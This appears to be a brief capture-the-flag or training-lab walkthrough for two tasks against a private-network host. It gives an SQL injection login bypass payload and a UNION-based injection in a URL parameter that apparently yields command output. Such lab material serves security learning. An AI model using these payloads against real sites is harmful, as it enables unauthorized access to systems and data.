## 10.1 p
```bash
#Open http://192.168.100.60/ in the browser
#In the login panel, enter the following SQL Injection payload:
# ' or 1=1-- x
#Submit the form to bypass login (task completes automatically)
```

## 10.2 p
```bash
#Open http://192.168.100.60/ in the browser
#Append the following SQL Injection payload to the URL:
# ?id=123 union select 'id','id','id'-- x
#The page displays the result of the id command (www-data)
#Submit/verify the task on the platform
```
